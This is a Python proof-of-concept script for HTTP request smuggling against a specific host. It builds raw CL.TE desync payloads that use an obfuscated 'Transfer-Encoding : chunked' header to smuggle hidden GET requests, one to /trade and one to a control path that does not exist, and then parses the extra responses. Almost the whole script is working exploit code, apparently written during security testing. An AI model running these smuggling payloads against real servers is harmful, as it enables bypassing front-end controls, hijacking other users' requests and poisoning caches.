import sys, re
sys.path.insert(0, ".")
from modules import desync as D

host, port, tls, path = D._host_port("https://testnet.ticko.xyz")

def send(payload):
    resp, _ = D._raw_send(host, port, tls, payload)
    return resp, [int(c) for c in re.findall(rb"HTTP/1\.[01] (\d{3})", resp)]

# 1) Benign baseline: exactly what test_tete sends
benign = (b"POST " + path.encode() + b" HTTP/1.1\r\n"
          b"Host: " + host.encode() + b"\r\n"
          b"Content-Length: 4\r\n"
          b"Connection: keep-alive\r\n\r\nAAAA")
r, c = send(benign)
print(f"benign     : codes={c} len={len(r)}")

# 2) Smuggle a GET to a path that EXISTS (/trade)
smuggle_real = (b"GET /trade HTTP/1.1\r\n"
                b"Host: " + host.encode() + b"\r\n"
                b"Connection: close\r\n\r\n")
payload_real = (b"POST " + path.encode() + b" HTTP/1.1\r\n"
                b"Host: " + host.encode() + b"\r\n"
                b"Content-Length: 4\r\n"
                b"Transfer-Encoding : chunked\r\n"   # same obf that fired
                b"Connection: keep-alive\r\n\r\n"
                b"5c\r\n" + smuggle_real + b"0\r\n\r\n")
r, c = send(payload_real)
print(f"smuggle /trade: codes={c} len={len(r)}")
if len(c) > 1:
    print("   <- 2nd response body (first 300 bytes):")
    idx = r.find(b"HTTP/1.1", r.find(b"HTTP/1.1") + 1)
    print("  ", r[idx:idx+300].decode("latin-1", "replace").replace("\r\n", " | "))

# 3) Smuggle a GET to a path that does NOT exist (control)
smuggle_404 = (b"GET /this-path-does-not-exist-xyz HTTP/1.1\r\n"
               b"Host: " + host.encode() + b"\r\n"
               b"Connection: close\r\n\r\n")
payload_404 = payload_real.replace(smuggle_real, smuggle_404)
r, c = send(payload_404)
print(f"smuggle /404  : codes={c} len={len(r)}")
